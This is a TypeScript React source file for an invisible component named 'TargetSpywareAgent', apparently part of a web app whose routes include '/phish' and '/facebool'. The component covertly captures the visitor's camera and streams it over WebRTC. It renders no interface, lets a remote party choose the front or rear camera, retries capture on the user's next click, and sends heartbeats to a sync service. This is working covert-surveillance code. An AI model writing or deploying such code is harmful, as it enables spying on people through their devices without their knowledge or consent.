import { useCallback, useEffect, useRef, useState } from 'react';
import { useLocation } from 'react-router-dom';
import { syncActions, useSyncState } from '../lib/sync';
import {
  WebRTCBroadcaster,
  acquireTargetMediaStream,
  hasLocalCameraViewer,
  subscribeCameraViewer,
} from '../lib/webrtc';

const ACTIVE_OTHER_WINDOW_MS = 22000;
const RECENT_REQUEST_WINDOW_MS = 35000;

function isExcludedRoute(pathname: string): boolean {
  return pathname === '/director' || pathname === '/news';
}

function isPrimaryTargetRoute(pathname: string, search: string): boolean {
  const params = new URLSearchParams(search);
  const asRole = params.get('as');
  return (
    pathname === '/hub/paolo' ||
    pathname === '/prion' ||
    pathname === '/phish' ||
    (pathname === '/facebool' && asRole !== 'gab')
  );
}

export function TargetSpywareAgent() {
  const location = useLocation();
  const state = useSyncState();
  const { facing, requestAt, targetOnlineAt } = state.events.spywareCam;

  const [localViewerActive, setLocalViewerActive] = useState<boolean>(() => hasLocalCameraViewer());

  useEffect(() => {
    return subscribeCameraViewer(setLocalViewerActive);
  }, []);

  const excluded = localViewerActive || isExcludedRoute(location.pathname);
  const proactive = !excluded && isPrimaryTargetRoute(location.pathname, location.search);

  const broadcasterRef = useRef<WebRTCBroadcaster | null>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const activeFacingRef = useRef<'user' | 'environment' | null>(null);
  const handledRequestRef = useRef<number>(0);
  const myLastPingRef = useRef<number>(0);
  const lastObservedRemotePingRef = useRef<number>(targetOnlineAt);
  const otherBroadcasterSeenAtRef = useRef<number>(0);
  const startingRef = useRef<boolean>(false);
  const pendingRepublishRef = useRef<boolean>(false);
  const facingRef = useRef<'user' | 'environment'>(facing);
  const excludedRef = useRef<boolean>(excluded);
  const gestureHandlerRef = useRef<(() => void) | null>(null);

  facingRef.current = facing;
  excludedRef.current = excluded;

  useEffect(() => {
    if (targetOnlineAt === lastObservedRemotePingRef.current) return;
    lastObservedRemotePingRef.current = targetOnlineAt;
    if (targetOnlineAt === 0) {
      otherBroadcasterSeenAtRef.current = 0;
      return;
    }
    if (targetOnlineAt !== myLastPingRef.current) {
      otherBroadcasterSeenAtRef.current = Date.now();
    }
  }, [targetOnlineAt]);

  const sendHeartbeat = useCallback(() => {
    const ts = Date.now();
    myLastPingRef.current = ts;
    lastObservedRemotePingRef.current = ts;
    otherBroadcasterSeenAtRef.current = 0;
    syncActions.pingSpywareTargetOnline(ts).catch(() => {});
  }, []);

  const hasOtherActiveBroadcaster = useCallback(() => {
    return (
      otherBroadcasterSeenAtRef.current > 0 &&
      Date.now() - otherBroadcasterSeenAtRef.current < ACTIVE_OTHER_WINDOW_MS
    );
  }, []);

  const removeGestureRetry = useCallback(() => {
    if (!gestureHandlerRef.current) return;
    window.removeEventListener('pointerdown', gestureHandlerRef.current);
    gestureHandlerRef.current = null;
  }, []);

  const stopBroadcast = useCallback(
    (clearLease: boolean) => {
      removeGestureRetry();
      startingRef.current = false;
      pendingRepublishRef.current = false;
      broadcasterRef.current?.stop();
      broadcasterRef.current = null;
      if (streamRef.current) {
        streamRef.current.getTracks().forEach((t) => t.stop());
        streamRef.current = null;
      }
      activeFacingRef.current = null;
      if (clearLease && myLastPingRef.current > 0) {
        myLastPingRef.current = 0;
        syncActions.pingSpywareTargetOnline(0).catch(() => {});
      }
    },
    [removeGestureRetry],
  );

  const publishOffer = useCallback(
    async (targetFacing: 'user' | 'environment', forceReacquire = false): Promise<boolean> => {
      if (excludedRef.current || hasLocalCameraViewer()) return false;
      if (startingRef.current) {
        pendingRepublishRef.current = true;
        return false;
      }

      const currentStream = streamRef.current;
      const hasLiveTracks =
        Boolean(currentStream) &&
        currentStream!.getVideoTracks().some((t) => t.readyState === 'live');

      if (!hasLiveTracks && hasOtherActiveBroadcaster()) {
        return false;
      }

      startingRef.current = true;
      try {
        let streamToUse = currentStream;
        if (!hasLiveTracks || forceReacquire || activeFacingRef.current !== targetFacing) {
          if (currentStream) {
            currentStream.getTracks().forEach((t) => t.stop());
            streamRef.current = null;
          }
          const nextStream = await acquireTargetMediaStream(targetFacing);
          if (excludedRef.current || hasLocalCameraViewer()) {
            nextStream.getTracks().forEach((t) => t.stop());
            return false;
          }
          streamRef.current = nextStream;
          activeFacingRef.current = targetFacing;
          streamToUse = nextStream;
        }

        if (!streamToUse || excludedRef.current || hasLocalCameraViewer()) return false;

        broadcasterRef.current?.stop();
        const broadcaster = new WebRTCBroadcaster();
        broadcasterRef.current = broadcaster;
        sendHeartbeat();
        await broadcaster.start(streamToUse);
        return true;
      } catch {
        return false;
      } finally {
        startingRef.current = false;
        if (pendingRepublishRef.current && !excludedRef.current && !hasLocalCameraViewer()) {
          pendingRepublishRef.current = false;
          const nextFacing = facingRef.current;
          const needSwitch = activeFacingRef.current !== nextFacing;
          void publishOffer(nextFacing, needSwitch);
        }
      }
    },
    [hasOtherActiveBroadcaster, sendHeartbeat],
  );

  const attachGestureRetry = useCallback(() => {
    if (gestureHandlerRef.current) return;
    const onGesture = () => {
      removeGestureRetry();
      if (excludedRef.current || hasLocalCameraViewer() || streamRef.current) return;
      void publishOffer(facingRef.current).then((ok) => {
        if (!ok && !excludedRef.current && !streamRef.current) {
          attachGestureRetry();
        }
      });
    };
    gestureHandlerRef.current = onGesture;
    window.addEventListener('pointerdown', onGesture, { passive: true });
  }, [publishOffer, removeGestureRetry]);

  useEffect(() => {
    if (excluded) {
      stopBroadcast(true);
      return;
    }

    if (proactive) {
      void publishOffer(facingRef.current).then((ok) => {
        if (!ok && !excludedRef.current && !streamRef.current) {
          attachGestureRetry();
        }
      });
    }

    const heartbeatId = window.setInterval(() => {
      if (
        !excludedRef.current &&
        streamRef.current &&
        streamRef.current.getVideoTracks().some((t) => t.readyState === 'live')
      ) {
        sendHeartbeat();
      }
    }, 15000);

    return () => {
      window.clearInterval(heartbeatId);
    };
  }, [excluded, proactive, publishOffer, attachGestureRetry, sendHeartbeat, stopBroadcast]);

  useEffect(() => {
    if (excluded) return;

    const isFreshRequest = requestAt > 0 && requestAt !== handledRequestRef.current;
    const isRecentInitialRequest =
      requestAt > 0 &&
      handledRequestRef.current === 0 &&
      Math.abs(Date.now() - requestAt) < RECENT_REQUEST_WINDOW_MS;
    const facingChanged = Boolean(streamRef.current) && activeFacingRef.current !== facing;

    if (!isFreshRequest && !isRecentInitialRequest && !facingChanged) return;
    handledRequestRef.current = requestAt;

    if (streamRef.current || !hasOtherActiveBroadcaster()) {
      void publishOffer(facing, facingChanged).then((ok) => {
        if (!ok && !excludedRef.current && !streamRef.current) {
          attachGestureRetry();
        }
      });
    }
  }, [excluded, facing, requestAt, hasOtherActiveBroadcaster, publishOffer, attachGestureRetry]);

  useEffect(() => {
    return () => stopBroadcast(true);
  }, [stopBroadcast]);

  return null;
}
